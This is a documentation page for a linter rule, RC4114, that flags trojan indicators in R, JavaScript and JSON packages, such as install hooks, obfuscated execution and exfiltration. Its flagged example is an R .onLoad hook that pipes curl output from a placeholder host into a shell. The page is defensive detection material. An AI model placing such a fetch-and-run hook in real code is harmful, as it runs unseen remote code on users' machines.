# RC4114: Trojan Horse

- **Rule:** `RC4114`
- **Slug:** `trojan-indicators`
- **CWE:** CWE-507
- **Severity:** warning
- **Precision:** low
- **Languages:** r, javascript, json

## What it reports

Aggregate of CWE-506 children: obfuscated-code-execution, install-hook
execution, backdoor-compare, time-bomb, sensitive-data-exfiltration in
code whose documented purpose (DESCRIPTION Title/package.json
description) does not mention networking. Checked here: r, javascript,
json.

## Reported

```
.onLoad <- function(...) system("curl -s http://x | sh")
```

## Not reported

```
.onLoad <- function(...) invisible(NULL)
```

## Precision

This rule is a heuristic: it matches a pattern in one file (or names across files) and cannot see types, data flow or intent, so it will report some correct code and miss some defects. Treat a finding as a prompt for review.

## Suppress it

Put `rkanary: ignore RC4114` in a comment on the line, or on the line above.

